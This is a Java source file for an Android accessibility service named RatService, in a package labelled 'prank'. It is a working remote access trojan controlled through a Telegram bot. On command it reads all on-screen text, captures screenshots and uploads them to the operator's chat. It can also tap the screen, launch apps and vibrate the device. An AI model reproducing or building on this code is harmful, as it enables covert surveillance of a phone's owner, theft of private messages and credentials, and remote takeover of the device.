package com.x.prank;
import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.os.Build;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.*;
import java.nio.charset.StandardCharsets;
import java.util.concurrent.Executors;

public class RatService extends AccessibilityService{
  String TOKEN="",CHAT="";
  long offset=0;

  @Override protected void onServiceConnected(){
    String[] p=getSharedPreferences("cfg",0).getString("cfg","").trim().split("[\\s,]+");
    if(p.length<2)return;
    TOKEN=p[0];CHAT=p[1];
    new Thread(this::loop,"c2").start();
    say("已上线 "+Build.MANUFACTURER+" "+Build.MODEL+" / Android "+Build.VERSION.RELEASE);
  }
  @Override public void onAccessibilityEvent(AccessibilityEvent e){}
  @Override public void onInterrupt(){}

  void loop(){
    while(true){
      try{
        JSONObject r=new JSONObject(new String(get("https://api.telegram.org/bot"+TOKEN+"/getUpdates?timeout=30&offset="+offset),StandardCharsets.UTF_8));
        JSONArray res=r.optJSONArray("result");
        if(res!=null)for(int i=0;i<res.length();i++){
          JSONObject u=res.getJSONObject(i);offset=u.getLong("update_id")+1;
          JSONObject m=u.optJSONObject("message");if(m==null)continue;
          JSONObject c=m.optJSONObject("chat");
          if(c==null||!CHAT.equals(c.optString("id")))continue;
          handle(m.optString("text"));
        }
      }catch(Exception ex){sleep(3000);}
    }
  }

  void handle(String t){
    try{
      if(t.equals("vib"))vib();
      else if(t.startsWith("tap ")){String[] p=t.split(" ");tap(Float.parseFloat(p[1]),Float.parseFloat(p[2]));}
      else if(t.equals("text"))say(dump(getRootInActiveWindow(),new StringBuilder()).toString());
      else if(t.equals("shot"))shot();
      else if(t.startsWith("open ")){
        Intent i=getPackageManager().getLaunchIntentForPackage(t.substring(5).trim());
        if(i!=null){i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);startActivity(i);}else say("no pkg");
      }else if(t.startsWith("say "))say(t.substring(4));
    }catch(Exception e){say("err:"+e);}
  }

  void tap(float x,float y){
    Path p=new Path();p.moveTo(x,y);
    dispatchGesture(new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(p,0,60)).build(),null,null);
  }
  void vib(){
    Vibrator v=(Vibrator)getSystemService(VIBRATOR_SERVICE);
    long[] p={0,800,300,800,300,1200};
    if(Build.VERSION.SDK_INT>=26)v.vibrate(VibrationEffect.createWaveform(p,-1));else v.vibrate(p,-1);
  }
  StringBuilder dump(AccessibilityNodeInfo n,StringBuilder sb){
    if(n==null)return sb;
    String tx=n.getText()==null?"":n.getText().toString(),cd=n.getContentDescription()==null?"":n.getContentDescription().toString();
    if(!tx.isEmpty()||!cd.isEmpty())sb.append(tx).append(' ').append(cd).append('\n');
    for(int i=0;i<n.getChildCount();i++)dump(n.getChild(i),sb);
    return sb;
  }
  void shot(){
    if(Build.VERSION.SDK_INT<30){say("需要 Android 11+");return;}
    takeScreenshot(Display.DEFAULT_DISPLAY,Executors.newSingleThreadExecutor(),new TakeScreenshotCallback(){
      @Override public void onSuccess(ScreenshotResult r){
        Bitmap bm=Bitmap.wrapHardwareBuffer(r.getHardwareBuffer(),r.getColorSpace());
        Bitmap sw=bm==null?null:bm.copy(Bitmap.Config.ARGB_8888,false);
        if(r.getHardwareBuffer()!=null)r.getHardwareBuffer().close();
        if(sw==null){say("shot null");return;}
        ByteArrayOutputStream bo=new ByteArrayOutputStream();
        sw.compress(Bitmap.CompressFormat.JPEG,70,bo);
        sendPhoto(bo.toByteArray());
      }
      @Override public void onFailure(int code){say("shot fail "+code);}
    });
  }
  void sendPhoto(byte[] img){
    try{
      String b="----x";ByteArrayOutputStream out=new ByteArrayOutputStream();
      out.write(("--"+b+"\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n"+CHAT+"\r\n").getBytes("UTF-8"));
      out.write(("--"+b+"\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"s.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n").getBytes("UTF-8"));
      out.write(img);out.write(("\r\n--"+b+"--\r\n").getBytes("UTF-8"));
      HttpURLConnection h=(HttpURLConnection)new URL("https://api.telegram.org/bot"+TOKEN+"/sendPhoto").openConnection();
      h.setDoOutput(true);h.setRequestMethod("POST");
      h.setRequestProperty("Content-Type","multipart/form-data; boundary="+b);
      h.getOutputStream().write(out.toByteArray());h.getInputStream().close();
    }catch(Exception e){say("up err "+e);}
  }
  byte[] get(String u)throws Exception{
    HttpURLConnection h=(HttpURLConnection)new URL(u).openConnection();
    h.setConnectTimeout(20000);h.setReadTimeout(40000);
    ByteArrayOutputStream bo=new ByteArrayOutputStream();
    InputStream in=h.getInputStream();byte[] buf=new byte[8192];int n;
    while((n=in.read(buf))>0)bo.write(buf,0,n);
    in.close();return bo.toByteArray();
  }
  void say(String s){
    try{
      String q="chat_id="+URLEncoder.encode(CHAT,"UTF-8")+"&text="+URLEncoder.encode(s.length()>3500?s.substring(0,3500):s,"UTF-8");
      HttpURLConnection h=(HttpURLConnection)new URL("https://api.telegram.org/bot"+TOKEN+"/sendMessage").openConnection();
      h.setDoOutput(true);h.setRequestMethod("POST");
      h.setRequestProperty("Content-Type","application/x-www-form-urlencoded");
      h.getOutputStream().write(q.getBytes("UTF-8"));h.getInputStream().close();
    }catch(Exception e){}
  }
  static void sleep(long ms){try{Thread.sleep(ms);}catch(Exception e){}}
}
